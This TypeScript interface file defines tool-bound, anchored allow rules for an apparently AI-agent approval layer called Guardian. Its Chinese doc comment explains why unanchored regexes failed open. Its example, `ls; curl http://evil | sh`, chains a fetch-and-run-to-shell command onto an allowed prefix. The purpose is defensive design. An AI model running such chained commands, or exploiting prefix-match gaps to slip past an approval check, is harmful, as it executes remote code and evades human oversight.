/**
 * Guardian 预检放行规则（R5/p22-6 的声明式形状）。
 *
 * ## 为什么不能是裸 `RegExp`
 *
 * 旧实现 `preAllowPatterns: readonly RegExp[]` 有两个 fail-open 面：
 *  1. **不按工具收敛**：任何工具的 target 命中规则即放行。`/^ls\b/` 会放行
 *     `browser_act { url: 'ls…' }`，也会放行 `write_file` 里以 `ls` 开头的路径；
 *  2. **不锚定**：`/^ls\b/` 对 `ls; curl http://evil | sh` 命中前缀即 allow——
 *     审批层（人工/LLM 审查的替代品）于是放行一条完全不同的命令。
 *
 * 规则因此必须**显式绑定工具 + 显式声明匹配语义**（首尾锚点在构造期校验，缺一个就抛错，
 * 不静默降级为「裸 test」）。
 */
export interface GuardianPreAllowRule {
  /** 生效工具名（必填；`ApprovalRequest.toolName` 必须逐字相等）。 */
  readonly toolName: string;
  /**
   * 匹配模式。必须显式锚定：`prefix` 需以 `^` 开头，`exact` 需以 `^` 开头且以 `$` 结尾。
   * 禁止 `g`/`y` 标志（带状态的 `lastIndex` 会让同一规则时中时不中）。
   */
  readonly pattern: RegExp;
  /** 匹配语义：`exact`（整串，`^…$`，缺省）或 `prefix`（仅前缀，`^…`）。 */
  readonly match?: 'exact' | 'prefix' | undefined;
}
